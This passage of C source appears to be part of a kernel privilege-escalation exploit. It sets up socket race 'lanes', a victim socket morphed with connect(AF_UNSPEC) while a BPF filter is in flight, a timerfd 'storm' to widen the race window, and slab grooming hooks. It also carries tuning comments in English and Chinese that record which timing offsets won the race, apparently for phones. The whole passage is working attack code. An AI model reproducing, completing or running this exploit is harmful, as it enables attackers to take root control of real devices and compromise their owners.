				     memory_order_acquire))
		cpu_relax_local();
	if (atomic_load_explicit(&argument->mb_stop, memory_order_acquire))
		return NULL;
	while (!atomic_load_explicit(&argument->mb_stop,
				     memory_order_acquire)) {
		if (mprotect(mp->page, mp->length, prot) == 0)
			atomic_fetch_add_explicit(&argument->mp_count, 1,
						  memory_order_relaxed);
		prot = prot == PROT_READ ? PROT_NONE : PROT_READ;
	}
	return NULL;
}
#endif

static void distinct_child_close_inherited_fds(void)
{
#ifdef __NR_close_range
	if (syscall(__NR_close_range, 3U, ~0U, 0) == 0)
		return;
#endif
	{
		struct rlimit limit;
		unsigned int max_fd = 4096U;
		unsigned int fd;

		if (getrlimit(RLIMIT_NOFILE, &limit) == 0 &&
		    limit.rlim_cur < (rlim_t)max_fd)
			max_fd = (unsigned int)limit.rlim_cur;
		for (fd = 3U; fd < max_fd; fd++)
			(void)close((int)fd);
	}
}

static pid_t distinct_spawn_old_process(struct distinct_old_arg *argument)
{
	pid_t pid = fork();

	if (pid == 0) {
		int helpers_created = 0;
		uint64_t wait_deadline;

		distinct_child_close_inherited_fds();
		wait_deadline = monotonic_ns() + UINT64_C(200000000);
#ifdef PHONE_MEMBARRIER
		pthread_t helpers[2];
		struct distinct_mb_arg mb_args[2];
		int helper_error;

		if (syscall(SYS_membarrier,
			    MEMBARRIER_CMD_REGISTER_PRIVATE_EXPEDITED,
			    0, 0) == 0) {
			for (int i = 0; i < 2; i++) {
				mb_args[i].argument = argument;
				mb_args[i].cpu = i;
				helper_error = pthread_create(
					&helpers[i], NULL,
					distinct_old_mb_worker, &mb_args[i]);
				if (helper_error == 0) {
					helpers_created++;
				} else {
					atomic_store_explicit(
						&argument->mb_helper_error,
						helper_error,
						memory_order_release);
				}
			}
		} else {
			atomic_store_explicit(&argument->mb_helper_error,
					      -EPERM, memory_order_release);
		}
#endif
#ifdef PHONE_MPROTECT
		pthread_t mp_helpers[2];
		struct distinct_mp_arg mp_args[2];
		for (int i = 0; i < 2; i++) {
			int helper_error;
			void *page;

			page = mmap(NULL, 2U * 1024U * 1024U,
				    PROT_READ | PROT_WRITE,
				    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
			if (page == MAP_FAILED)
				continue;
			mp_args[i].argument = argument;
			mp_args[i].cpu = i;
			mp_args[i].page = page;
			mp_args[i].length = 2U * 1024U * 1024U;
			helper_error = pthread_create(
				&mp_helpers[i], NULL,
				distinct_old_mp_worker, &mp_args[i]);
			if (helper_error == 0) {
				helpers_created++;
			} else {
				atomic_store_explicit(
					&argument->mb_helper_error,
					helper_error,
					memory_order_release);
			}
		}
#endif
		while (helpers_created > 0 &&
		       atomic_load_explicit(&argument->mb_helper_ready,
					    memory_order_acquire) <
			       helpers_created &&
		       monotonic_ns() < wait_deadline)
			cpu_relax_local();
		(void)distinct_old_thread(argument);
#ifdef PHONE_OLD_HOLD
		atomic_store_explicit(&argument->mb_stop, 1,
				      memory_order_release);
		for (;;)
			pause();
#else
		argument->fd = -1;
		_exit(0);
#endif
	}
	return pid;
}
#endif

static void distinct_lane_init(struct distinct_dual_lane *lane, int fd,
			       int cpu, bool sender,
			       const struct sockaddr_in6 *destination,
			       struct distinct_old_arg *old)
{
	memset(lane, 0, sizeof(*lane));
	atomic_init(&lane->ready, 0);
	atomic_init(&lane->go, 0);
	atomic_init(&lane->cancel, 0);
	atomic_init(&lane->done, 0);
	lane->fd = fd;
	lane->cpu = cpu;
	lane->sender = sender;
	lane->destination = *destination;
	lane->old = old;
	lane->early_l = -1;
	lane->early_v = -1;
	lane->late_l = -1;
	lane->late_v = -1;
	lane->accepted_fd = -1;
	lane->listener_mode = false;
}

static void distinct_sample_v(struct distinct_dual_lane *lane, ssize_t sent,
			      bool early)
{
	if (early)
		lane->early_v = sent;
	else
		lane->late_v = sent;
	if (sent != (ssize_t)OOO_LEN)
		return;
	lane->v_send_ns = monotonic_ns();
	lane->v_done = true;
	lane->l_before_v = lane->l_done;
	lane->peer_inflight_at_v =
		atomic_load_explicit(&lane->old->done,
				     memory_order_acquire) == 0;
	lane->peer_inflight_sampled = true;
}

static int distinct_lane_connect_until(int fd,
				       const struct sockaddr *address,
				       socklen_t address_length,
				       uint64_t deadline_ns)
{
	unsigned int fast_attempts = 0;

	for (;;) {
		int result = connect(fd, address, address_length);

		if (result == 0 || (result < 0 && errno == EISCONN))
			return 0;
		if (result < 0 && errno != EINPROGRESS && errno != EALREADY &&
		    errno != EINTR)
			return errno;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		if (fast_attempts >= DISTINCT_FAST_CONNECTS)
			break;
		fast_attempts++;
		cpu_relax_local();
	}

	for (;;) {
		struct pollfd descriptor = { .fd = fd, .events = POLLOUT };
		uint64_t now = monotonic_ns();
		uint64_t remaining_ns;
		int timeout_ms;
		int result;
		int socket_error = 0;
		socklen_t error_length = sizeof(socket_error);

		if (interrupted != 0 || now >= deadline_ns)
			return ETIMEDOUT;
		remaining_ns = deadline_ns - now;
		timeout_ms = (int)((remaining_ns + UINT64_C(999999)) /
				   UINT64_C(1000000));
		if (timeout_ms < 1)
			timeout_ms = 1;
		result = poll(&descriptor, 1, timeout_ms);
		if (result < 0) {
			if (errno == EINTR)
				continue;
			return errno;
		}
		if (result == 0)
			return ETIMEDOUT;
		if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &socket_error,
			       &error_length) != 0)
			return errno;
		return socket_error;
	}
}

static void *distinct_dual_thread(void *opaque)
{
	struct distinct_dual_lane *lane = opaque;
	unsigned char lost[LOST_LEN];
	unsigned char victim_data[OOO_LEN];
	int result;
	int saved;

	(void)pthread_setname_np(pthread_self(),
				lane->sender ? "distinct-q" : "distinct-v");
	lane->final_error = pin_current_thread(lane->cpu);
	if (lane->final_error != 0)
		goto out;
	if (lane->sender && distinct_dual_prefill_hook)
		distinct_dual_prefill_hook(lane->cpu);
	memset(lost, 'L', sizeof(lost));
	memset(victim_data, 'V', sizeof(victim_data));
	atomic_store_explicit(&lane->ready, 1, memory_order_release);
	{
		int probe_err = distinct_qslot_timed_probe(lane);

		if (probe_err != 0) {
			lane->final_error = probe_err;
			goto out;
		}
	}
	while (atomic_load_explicit(&lane->go, memory_order_acquire) == 0) {
		if (atomic_load_explicit(&lane->cancel,
					 memory_order_acquire) != 0 || stopping()) {
			lane->final_error = ECANCELED;
			goto out;
		}
		(void)distinct_futex_wait(&lane->go, 0);
	}
	if (atomic_load_explicit(&lane->cancel, memory_order_acquire) != 0) {
		lane->final_error = ECANCELED;
		goto out;
	}
	if (lane->sender && distinct_dual_qslot_release_hook) {
		uint64_t expire = __atomic_load_n(
			&lane->old->storm_expire_ns, __ATOMIC_ACQUIRE);
		uint64_t sb_attempt = __atomic_load_n(
			&g_storm_attempt_send_before_ns, __ATOMIC_ACQUIRE);
		uint64_t send_before = sb_attempt != 0 ?
			sb_attempt : g_storm_send_before_ns;
		int release_error;

		if (expire != 0)
			__atomic_store_n(&g_qslot_target_ns,
					 expire > send_before ?
					 expire - send_before : 0,
					 __ATOMIC_RELEASE);
		release_error = distinct_dual_qslot_release_hook();
		atomic_store_explicit(&g_dual_release_done, 1,
				      memory_order_release);
		if (release_error != 0) {
			lane->final_error = release_error;
			goto out;
		}
	}
	{
		uint64_t gate_end = monotonic_ns() + UINT64_C(2000000);

		/* v lane: wait until q finished draining its release guards
		 * (simultaneous open needs both connects in flight together). */
		if (!lane->sender)
			while (!stopping() &&
			       atomic_load_explicit(&lane->cancel,
						    memory_order_acquire) == 0 &&
			       atomic_load_explicit(&g_dual_release_done,
						    memory_order_acquire) == 0 &&
			       monotonic_ns() < gate_end)
				cpu_relax_local();
		/* both lanes: hold off until the main thread has morphed the
		 * victim socket.  The lanes are woken before the morph delay
		 * so q's guard drain runs in parallel with it. */
		while (!stopping() &&
		       atomic_load_explicit(&lane->cancel,
					    memory_order_acquire) == 0 &&
		       atomic_load_explicit(&g_dual_morph_done,
					    memory_order_acquire) == 0 &&
		       monotonic_ns() < gate_end)
			cpu_relax_local();
	}
	if (atomic_load_explicit(&lane->cancel, memory_order_acquire) != 0) {
		lane->final_error = ECANCELED;
		goto out;
	}
	while (!stopping() && monotonic_ns() < lane->start_ns)
		cpu_relax_local();
	lane->connect_start_ns = monotonic_ns();
	result = connect(lane->fd,
			 (const struct sockaddr *)&lane->destination,
			 sizeof(lane->destination));
	saved = result == 0 ? 0 : errno;
	lane->connect_return_ns = monotonic_ns();
	lane->first_connect_errno = saved;
	if (result != 0 && saved != EINPROGRESS && saved != EALREADY &&
	    saved != EINTR && saved != EISCONN) {
		lane->final_error = saved;
		goto out;
	}
	if (lane->sender) {
		lane->early_l = send(lane->fd, lost, sizeof(lost),
				     MSG_DONTWAIT | MSG_NOSIGNAL);
		lane->l_done = lane->early_l == (ssize_t)sizeof(lost);
		{
			ssize_t ev = send(lane->fd, victim_data,
					  sizeof(victim_data),
					  MSG_DONTWAIT | MSG_NOSIGNAL);
			lane->early_v_errno = ev < 0 ? errno : 0;
			distinct_sample_v(lane, ev, true);
		}
	}
	lane->final_error = distinct_lane_connect_until(
		lane->fd, (const struct sockaddr *)&lane->destination,
		sizeof(lane->destination), lane->deadline_ns);
	if (lane->final_error != 0)
		goto out;
	lane->connected_ns = monotonic_ns();
	if (lane->sender && !lane->l_done) {
		lane->late_l = send(lane->fd, lost, sizeof(lost),
				    MSG_DONTWAIT | MSG_NOSIGNAL);
		lane->l_done = lane->late_l == (ssize_t)sizeof(lost);
	}
	if (lane->sender && lane->l_done && !lane->v_done) {
		ssize_t lv = send(lane->fd, victim_data, sizeof(victim_data),
				  MSG_DONTWAIT | MSG_NOSIGNAL);
		lane->late_v_errno = lv < 0 ? errno : 0;
		distinct_sample_v(lane, lv, false);
	}
	if (lane->sender && (!lane->l_done || !lane->v_done))
		lane->final_error = errno != 0 ? errno : EIO;

out:
	atomic_store_explicit(&lane->ready, 1, memory_order_release);
	atomic_store_explicit(&lane->done, 1, memory_order_release);
	return NULL;
}

static void *distinct_q_listener_thread(void *opaque)
{
	struct distinct_dual_lane *lane = opaque;
	unsigned char lost[LOST_LEN];
	unsigned char victim_data[OOO_LEN];
	int accepted = -1;
	int saved = 0;

	(void)pthread_setname_np(pthread_self(), "distinct-qlist");
	lane->final_error = pin_current_thread(lane->cpu);
	if (lane->final_error != 0)
		goto out;
	if (distinct_dual_prefill_hook)
		distinct_dual_prefill_hook(lane->cpu);
	memset(lost, 'L', sizeof(lost));
	memset(victim_data, 'V', sizeof(victim_data));
	atomic_store_explicit(&lane->ready, 1, memory_order_release);
	while (atomic_load_explicit(&lane->go, memory_order_acquire) == 0) {
		if (atomic_load_explicit(&lane->cancel,
					 memory_order_acquire) != 0 ||
		    stopping()) {
			lane->final_error = ECANCELED;
			goto out;
		}
		(void)distinct_futex_wait(&lane->go, 0);
	}
	if (atomic_load_explicit(&lane->cancel, memory_order_acquire) != 0) {
		lane->final_error = ECANCELED;
		goto out;
	}
	lane->connect_start_ns = monotonic_ns();
	for (;;) {
		accepted = accept(lane->fd, NULL, NULL);
		if (accepted >= 0)
			break;
		saved = errno;
		if (saved != EAGAIN && saved != EWOULDBLOCK && saved != EINTR) {
			lane->final_error = saved;
			goto out;
		}
		if (stopping() ||
		    atomic_load_explicit(&lane->cancel, memory_order_acquire) != 0) {
			lane->final_error = ECANCELED;
			goto out;
		}
		if (monotonic_ns() >= lane->deadline_ns) {
			lane->final_error = ETIMEDOUT;
			goto out;
		}
		{
			struct pollfd pfd = { .fd = lane->fd, .events = POLLIN };
			int pr = poll(&pfd, 1, 1);
			if (pr < 0 && errno != EINTR) {
				lane->final_error = errno;
				goto out;
			}
		}
	}
	lane->connect_return_ns = monotonic_ns();
	lane->connected_ns = lane->connect_return_ns;
	lane->accepted_fd = accepted;
	{
		int one = 1;
		(void)setsockopt(accepted, IPPROTO_TCP, TCP_NODELAY, &one,
				 sizeof(one));
	}
	lane->early_l = send(accepted, lost, sizeof(lost),
			     MSG_DONTWAIT | MSG_NOSIGNAL);
	lane->l_done = lane->early_l == (ssize_t)sizeof(lost);
	distinct_sample_v(lane,
		send(accepted, victim_data, sizeof(victim_data),
		     MSG_DONTWAIT | MSG_NOSIGNAL), true);
	if (!lane->l_done || !lane->v_done)
		lane->final_error = errno != 0 ? errno : EIO;
out:
	atomic_store_explicit(&lane->ready, 1, memory_order_release);
	atomic_store_explicit(&lane->done, 1, memory_order_release);
	return NULL;
}

static bool race_log_verbose(void)
{
	static int cached = -1;

	if (cached < 0) {
		const char *e = getenv("UAR_RACE_VERBOSE");

		cached = (e != NULL && e[0] != '\0' && atoi(e) != 0) ? 1 : 0;
	}
	return cached != 0;
}

#define RACE_VERBOSE_LOG(...) \
	do { \
		if (race_log_verbose()) \
			fprintf(stderr, __VA_ARGS__); \
	} while (0)

static bool distinct_wait_lanes(struct distinct_dual_lane *v_lane,
				struct distinct_dual_lane *q_lane,
				atomic_int *field_v, atomic_int *field_q,
				uint64_t deadline_ns)
{
	while (atomic_load_explicit(field_v, memory_order_acquire) == 0 ||
	       atomic_load_explicit(field_q, memory_order_acquire) == 0) {
		(void)v_lane;
		(void)q_lane;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return false;
		cpu_relax_local();
	}
	return true;
}

/* Diagnostic only: one line per attempt with the phase split.  Segment
 * names: prep = loop top -> lanes ready (victim/q sockets + connect or
 * accept); oldw = -> old thread ready (its connect + cool); arm = ->
 * storm_armed/armed (6000 timerfd arm + lead sleep); morph = -> victim
 * connect(AF_UNSPEC) returned; lanes = -> both lanes done + joins (lead
 * wait + QSLOT probe + race + sampling); gate = -> usable_gate decided;
 * held = -> usable-only block (shutdown shield, old.done, RACEPOLL,
 * post-reads); tail = -> round end (keeper/close/teardown). */
#define ATTIME_EMIT(stage) do { \
	uint64_t at_e = monotonic_ns(); \
	unsigned long long d_prep = at_ready ? \
		(unsigned long long)((at_ready - at_t0) / 1000U) : 0ULL; \
	unsigned long long d_oldw = (at_ready && at_oldready) ? \
		(unsigned long long)((at_oldready - at_ready) / 1000U) : 0ULL; \
	unsigned long long d_flush = (at_oldready && at_flushed) ? \
		(unsigned long long)((at_flushed - at_oldready) / 1000U) : 0ULL; \
	unsigned long long d_arm = (at_flushed && at_armed) ? \
		(unsigned long long)((at_armed - at_flushed) / 1000U) : 0ULL; \
	unsigned long long d_morph = (at_armed && at_morph) ? \
		(unsigned long long)((at_morph - at_armed) / 1000U) : 0ULL; \
	unsigned long long d_lanes = (at_morph && at_lanes) ? \
		(unsigned long long)((at_lanes - at_morph) / 1000U) : 0ULL; \
	unsigned long long d_gate = (at_lanes && at_gate) ? \
		(unsigned long long)((at_gate - at_lanes) / 1000U) : 0ULL; \
	unsigned long long d_held = (at_gate && at_held) ? \
		(unsigned long long)((at_held - at_gate) / 1000U) : 0ULL; \
	uint64_t at_last = at_held ? at_held : \
		(at_gate ? at_gate : (at_lanes ? at_lanes : \
		(at_morph ? at_morph : (at_armed ? at_armed : \
		(at_flushed ? at_flushed : \
		(at_oldready ? at_oldready : (at_ready ? at_ready : at_t0))))))); \
	fprintf(stderr, \
		"ATTIME a=%u st=%s rearm=%u total_us=%llu prep_us=%llu oldw_us=%llu flush_us=%llu arm_us=%llu morph_us=%llu lanes_us=%llu gate_us=%llu held_us=%llu tail_us=%llu\n", \
		attempt, (stage), \
		(unsigned)(__atomic_load_n(&g_storm_rearm, __ATOMIC_RELAXED) - \
			   at_rearm0), \
		(unsigned long long)((at_e - at_t0) / 1000U), \
		d_prep, d_oldw, d_flush, d_arm, d_morph, d_lanes, d_gate, \
		d_held, \
		(unsigned long long)(at_e > at_last ? \
		(at_e - at_last) / 1000U : 0U)); \
} while (0)

static int distinct_run_dual_race(const struct distinct_config *config,
				  const struct sock_filter *filter,
				  int old_cpu, int morph_cpu, int v_cpu,
				  int q_cpu,
				  struct distinct_race_result *result)
{
	unsigned int attempt;
	unsigned int attempts_done = 0;
	unsigned int pi_miss = 0;
	unsigned int ooo_miss = 0;
	unsigned int gate_miss = 0;
	unsigned int usable_root_ooo0 = 0;
	unsigned int usable_root_rmem = 0;
	unsigned int usable_root_info = 0;
	int last_early_v = -1;
	int last_late_v = -1;
	int last_ve_errno = 0;
	int last_vl_errno = 0;
	unsigned int pi_unsampled = 0;
	unsigned int pi_late = 0;
	unsigned int gate_dead_streak = 0;
	unsigned int gate_abort_limit = 0;
	bool gate_abort_now = false;
	bool last_held = false;

	/* Each stage starts from the un-biased send_before. */
	g_storm_sb_bias_ns = 0;
	{
		const char *ga = getenv("GATE_MISS_ABORT");

		if (ga != NULL)
			gate_abort_limit = (unsigned int)strtoul(ga, NULL, 0);
		fprintf(stderr, "RACE_ABORT_CFG limit=%u raw=%s\n",
			gate_abort_limit, ga != NULL ? ga : "(null)");
	}

	memset(result, 0, sizeof(*result));
	result->victim_fd = -1;
	result->q_fd = -1;
	result->old_fd = -1;
	for (attempt = 1; attempt <= config->attempts && !stopping(); attempt++) {
		/* Checked at the top of the loop: the tail-of-body check
		 * sits behind paths that skip it (retained-socket
		 * quarantine continues straight to the next round), so a
		 * slot whose groomed state can never pass the gate kept
		 * burning all 32 attempts. */
		if (gate_abort_limit != 0 &&
		    gate_dead_streak >= gate_abort_limit) {
			fprintf(stderr,
				"RACE_ABORT_GATE attempts=%u pi_miss=%u (unsampled=%u late=%u) ooo_miss=%u\n",
				attempts_done, pi_miss, pi_unsampled, pi_late,
				ooo_miss);
			break;
		}
		struct sockaddr_in6 victim_address;
		struct sockaddr_in6 q_address;
		struct sockaddr unspecified = { .sa_family = AF_UNSPEC };
#ifdef PHONE_CHILD_OLD
		struct distinct_old_arg *old_shared = NULL;
#define old (*old_shared)
#else
		struct distinct_old_arg old;
#endif
		struct distinct_dual_lane v_lane;
		struct distinct_dual_lane q_lane;
#ifdef PHONE_CHILD_OLD
		pid_t old_pid = -1;
#else
		pthread_t old_thread_id;
#endif
		pthread_t v_thread_id;
		pthread_t q_thread_id;
		uint64_t start_ns;
		/* Per-attempt phase timestamps (ATTIME diagnostic).  All
		 * monotonic ns, zero = phase never reached. */
		uint64_t at_t0 = monotonic_ns();
		uint64_t at_ready = 0;
		uint64_t at_oldready = 0;
		uint64_t at_flushed = 0;
		uint64_t at_armed = 0;
		uint64_t at_morph = 0;
		uint64_t at_lanes = 0;
		uint64_t at_gate = 0;
		uint64_t at_held = 0;
		unsigned int at_rearm0 = __atomic_load_n(&g_storm_rearm,
							 __ATOMIC_RELAXED);
		const char *at_stage = "start";
#ifdef PHONE_WARM
		(void)pin_current_thread(v_cpu);
		busy_wait_us(50000);
		(void)pin_current_thread(q_cpu);
		busy_wait_us(50000);
#endif
		uint64_t deadline_ns;
		uint64_t morph_ns = 0;
		unsigned int victim_ooo = 0;
		unsigned int victim_ooo_after = 0;
		unsigned int victim_rmem = UINT_MAX;
		unsigned int victim_backlog = UINT_MAX;
		int victim_fd = -1;
		int q_fd = -1;
		int info_error = 0;
		int post_info_error = 0;
		int rmem_error = 0;
		int thread_error;
		bool old_started = false;
		bool v_started = false;
		bool q_started = false;
		bool old_joined = false;
		bool v_joined = false;
		bool q_joined = false;
		bool lanes_ready = false;
		bool lanes_done = false;
		bool morphed = false;
		bool candidate_gate;
		bool root_gate;
		bool usable_gate;
		bool connected;
		uint16_t victim_port = (uint16_t)(DISTINCT_BASE_PORT + lab_port_shift +
						   config->port_offset + attempt - 1U);
		uint16_t q_port = (uint16_t)(DISTINCT_BASE_PORT + lab_port_shift +
						DISTINCT_PORT_GAP + config->port_offset +
						attempt - 1U);

		if (pin_current_thread(morph_cpu) != 0)
			return EINVAL;
#ifdef PHONE_CHILD_OLD
		old_shared = mmap(NULL, sizeof(*old_shared),
				  PROT_READ | PROT_WRITE,
				  MAP_SHARED | MAP_ANONYMOUS, -1, 0);
		if (old_shared == MAP_FAILED) {
			old_shared = NULL;
			info_error = ENOMEM;
			goto safe_round_done;
		}
		memset(old_shared, 0, sizeof(*old_shared));
		old_shared->fd = -1;
#endif
		victim_fd = distinct_make_victim(filter, victim_port,
						 &victim_address);
		if (victim_fd < 0) {
			info_error = -victim_fd;
			victim_fd = -1;
			goto safe_round_done;
		}
		q_fd = distinct_make_q(q_port, &q_address);
		if (q_fd < 0) {
			info_error = -q_fd;
			q_fd = -1;
			goto safe_round_done;
		}
		distinct_old_init(&old, ntohs(victim_address.sin6_port), old_cpu);
		distinct_lane_init(&v_lane, victim_fd, v_cpu, false, &q_address,
				   &old);
		distinct_lane_init(&q_lane, q_fd, q_cpu, true, &victim_address,
				   &old);
		{
			const char *qse = getenv("Q_LISTEN");
			q_lane.listener_mode = (qse && atoi(qse) != 0);
		}
		if (q_lane.listener_mode && listen(q_fd, 16) != 0) {
			info_error = errno;
			goto safe_round_done;
		}
#ifdef PHONE_CHILD_OLD
		old_pid = distinct_spawn_old_process(old_shared);
		if (old_pid < 0) {
			info_error = errno;
			goto safe_round_done;
		}
		old_started = true;
#endif
		thread_error = pthread_create(&v_thread_id, NULL,
					      distinct_dual_thread, &v_lane);
		if (thread_error != 0) {
			info_error = thread_error;
			goto safe_round_done;
		}
		v_started = true;
		thread_error = pthread_create(&q_thread_id, NULL,
					      q_lane.listener_mode ?
					      distinct_q_listener_thread :
					      distinct_dual_thread, &q_lane);
		if (thread_error != 0) {
			info_error = thread_error;
			goto safe_round_done;
		}
		q_started = true;
		lanes_ready = distinct_wait_lanes(
			&v_lane, &q_lane, &v_lane.ready, &q_lane.ready,
			deadline_after_ms(BARRIER_TIMEOUT_MS));
		if (!lanes_ready) {
			info_error = ETIMEDOUT;
			goto safe_round_done;
		}
		at_ready = monotonic_ns();
		at_stage = "ready";
#ifndef PHONE_CHILD_OLD
		thread_error = pthread_create(&old_thread_id, NULL,
					      distinct_old_thread, &old);
		if (thread_error != 0) {
			info_error = thread_error;
			goto safe_round_done;
		}
		old_started = true;
#endif
		if (!distinct_wait_nonzero(&old.ready,
					   deadline_after_ms(BARRIER_TIMEOUT_MS)) ||
		    atomic_load_explicit(&old.error, memory_order_acquire) != 0) {
			info_error = atomic_load_explicit(&old.error,
							  memory_order_acquire);
			if (info_error == 0)
				info_error = ETIMEDOUT;
			goto safe_round_done;
		}
		at_oldready = monotonic_ns();
		at_stage = "oldready";
		{
			const char *ce = getenv("COOL_MS");
			unsigned long cool_ms = ce ? strtoul(ce, NULL, 0) : 100UL;
			if (cool_ms > 0) {
				struct timespec cts;
				cts.tv_sec = (time_t)(cool_ms / 1000UL);
				cts.tv_nsec = (long)((cool_ms % 1000UL) * 1000000UL);
				(void)nanosleep(&cts, NULL);
			}
		}
		/* 2.0: 先放 old 线程去装表（6000 timerfd 的 settime 要 ~5ms），
		 * 主线程这段时间把上一 attempt 留下的 partial slab 用 256 个
		 * topup guard 清掉（~3.6ms）——以前这两段是串行的：flush
		 * 先跑完才放 old.go，每次 attempt 白等 ~3.6ms。storm 在
		 * expire = arm_start + lead（≥12ms）之后才响，flush 一定赶得上。
		 * at_flushed 的 flush_us 从此包含 old.go 唤醒 + flush 本身。 */
		{
			/* Cover the send path up to the victim's BPF hot path
			 * under both fast and loaded CPU states.  Attempt 1
			 * uses exactly the configured base (the 2.1.26 lesson:
			 * too-small send_before fires the storm before the
			 * filter), then alternate both sides so a default
			 * 4-attempt slot still tries 80/90/70/100 us for the
			 * default 80 us base instead of only the early tail. */
			/* 1.85: 命中的 attempt 全部落在 100~150us（见 App 侧
			 * 注释里 1.50~1.61 的 140/180 甜点，1.83/1.84 的
			 * 胜出值也是 110~140）。旧的表把 -80/-100/-120 放在
			 * 第 12~14 次，前面 11 次全在 155us 以上 → 靠运气才
			 * 赢。改成先把负档铺开：a1..a7 是 200→80us 的下降
			 * 序列（再叠加 bias 每 miss -20us 会更快压到甜点），
			 * 正档留到后半段兜底。 */
			static const int sweep_us[16] = {
				0, -20, -40, -60, -80, -100, -120, 10,
				-10, -30, -50, -70, 20, 30, 45, 80
			};
			int64_t sb = (int64_t)g_storm_send_before_ns +
				(int64_t)sweep_us[(attempt - 1U) % 16U] *
				INT64_C(1000) + (int64_t)g_storm_sb_bias_ns;

			if (sb < INT64_C(15000))
				sb = INT64_C(15000);
			__atomic_store_n(&g_storm_attempt_send_before_ns,
					 (uint64_t)sb, __ATOMIC_RELEASE);
		}
		atomic_store_explicit(&old.go, 1, memory_order_release);
		distinct_futex_wake(&old.go);
		if (distinct_dual_flush_hook)
			distinct_dual_flush_hook();
		at_flushed = monotonic_ns();
		at_stage = "flushed";
		if (g_storm_enabled &&
		    !distinct_wait_nonzero(&old.storm_armed,
					   deadline_after_ms(BARRIER_TIMEOUT_MS))) {
			info_error = ETIMEDOUT;
			goto safe_round_done;
		}
		if (!distinct_wait_nonzero(&old.armed,
					   deadline_after_ms(BARRIER_TIMEOUT_MS))) {
			info_error = ETIMEDOUT;
			goto safe_round_done;
		}
		at_armed = monotonic_ns();
		at_stage = "armed";
		/* Wake both lanes now: the q lane drains its 32 release guards
		 * while the main thread sits in the morph delay, so the drain
		 * costs no extra latency on the armed -> v-send path (1.75
		 * showed the serialised drain pushed the v send past old's
		 * send: 11/14 late).  Both lanes wait for g_dual_morph_done
		 * before connecting. */
		atomic_store_explicit(&g_dual_morph_done, 0,
				      memory_order_release);
		atomic_store_explicit(&g_dual_release_done,
				      distinct_dual_qslot_release_hook == NULL ?
				      1 : 0, memory_order_release);
		atomic_store_explicit(&v_lane.go, 1, memory_order_release);
		distinct_futex_wake(&v_lane.go);
		atomic_store_explicit(&q_lane.go, 1, memory_order_release);
		distinct_futex_wake(&q_lane.go);
		{
			/* Morph only after the hrtimer storm has actually
			 * expired on old_cpu.  When the storm fires inside
			 * the victim BPF hot path, old_cpu is paused in that
			 * filter at +send_before; delaying the morph until a
			 * little after that point guarantees connect(AF_UNSPEC)
			 * runs while the filter is in flight even when the
			 * pre-filter syscall path is longer on a loaded CPU.
			 * A fixed 50 us delay used to race ahead of the
			 * filter start and made almost every candidate attempt
			 * fail root_rmem. */
			unsigned int morph_delay_us = config->delay_us;

			if (g_storm_enabled) {
				uint64_t sb_attempt = __atomic_load_n(
					&g_storm_attempt_send_before_ns,
					__ATOMIC_ACQUIRE);
				uint64_t sb = sb_attempt != 0 ?
					sb_attempt : g_storm_send_before_ns;
				uint64_t after_us = (sb + UINT64_C(999)) /
					UINT64_C(1000) + 50U;

				if (after_us > morph_delay_us &&
				    after_us <= UINT64_C(10000))
					morph_delay_us = (unsigned int)after_us;
			}
			busy_wait_us(morph_delay_us);
		}
		if (connect(victim_fd, &unspecified, sizeof(unspecified)) != 0) {
			info_error = errno;
			goto safe_round_done;
		}
		morph_ns = monotonic_ns();
		morphed = true;
		at_morph = morph_ns;
		at_stage = "morph";
		result->quarantine_required = true;
		{
			int defer_zero = 0;
			(void)setsockopt(victim_fd, IPPROTO_TCP, TCP_DEFER_ACCEPT,
					 &defer_zero, sizeof(defer_zero));
		}
#if defined(PHONE_MEMBARRIER) || defined(PHONE_MPROTECT)
		atomic_store_explicit(&old.mb_start, 1,
				      memory_order_release);
#endif
		start_ns = monotonic_ns() + config->lead_ns;
		deadline_ns = deadline_after_ms(CONNECT_TIMEOUT_MS);
		v_lane.start_ns = start_ns + config->v_lag_ns;
		q_lane.start_ns = start_ns + config->q_lag_ns;
		v_lane.deadline_ns = deadline_ns;
		q_lane.deadline_ns = deadline_ns;
		atomic_store_explicit(&g_dual_morph_done, 1,
				      memory_order_release);
		lanes_done = distinct_wait_lanes(
			&v_lane, &q_lane, &v_lane.done, &q_lane.done,
			deadline_ns);
		if (!lanes_done) {
			atomic_store_explicit(&v_lane.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&q_lane.cancel, 1,
					      memory_order_release);
		}
		(void)pthread_join(v_thread_id, NULL);
		v_joined = true;
		(void)pthread_join(q_thread_id, NULL);
		q_joined = true;
		if (q_lane.listener_mode && q_lane.accepted_fd >= 0) {
			if (q_fd >= 0)
				close(q_fd);
			q_fd = q_lane.accepted_fd;
			q_lane.accepted_fd = -1;
		}
		at_lanes = monotonic_ns();
		at_stage = "lanes";
		info_error = read_ooo_packets(victim_fd, &victim_ooo);
		candidate_gate = q_lane.v_done &&
			q_lane.peer_inflight_sampled &&
			q_lane.peer_inflight_at_v && victim_ooo != 0U;
		connected = v_lane.final_error == 0 && q_lane.final_error == 0;
		usable_gate = candidate_gate && connected && q_lane.l_before_v;
		attempts_done++;
		at_gate = monotonic_ns();
		at_stage = "gate";
		{
			uint64_t ons = old.send_end_ns >= old.send_start_ns ?
				old.send_end_ns - old.send_start_ns : 0;
			bool held = atomic_load_explicit(&old.done,
							 memory_order_acquire) == 0 ||
				ons >= UINT64_C(500000);

			last_held = held;
			if (held)
				__atomic_fetch_add(&g_attempt_old_held, 1U,
						   __ATOMIC_RELAXED);
			else {
				__atomic_fetch_add(&g_attempt_old_short, 1U,
						   __ATOMIC_RELAXED);
				/* 1.86: 步进 20→10us，下限 -60→-50。
				 * 1.83~1.85 的命中值：60/110/120/120/140/160/180，
				 * 200 一次没中过；步进太大会越过后再回弹。 */
				g_storm_sb_bias_ns -= 10000;
				if (g_storm_sb_bias_ns < -50000)
					g_storm_sb_bias_ns = -50000;
			}
		}
		last_early_v = (int)q_lane.early_v;
		last_late_v = (int)q_lane.late_v;
		last_ve_errno = q_lane.early_v_errno;
		last_vl_errno = q_lane.late_v_errno;
		if (!usable_gate) {
			if (!q_lane.peer_inflight_sampled) {
				pi_miss++;
				pi_unsampled++;
			} else if (!q_lane.peer_inflight_at_v) {
				pi_miss++;
				pi_late++;
			}
			else if (!q_lane.v_done || victim_ooo == 0U)
				ooo_miss++;
			else
				gate_miss++;
		}
		/* A long streak of pure pi_miss (the old thread already
		 * finished before v sent, so the window was never open)
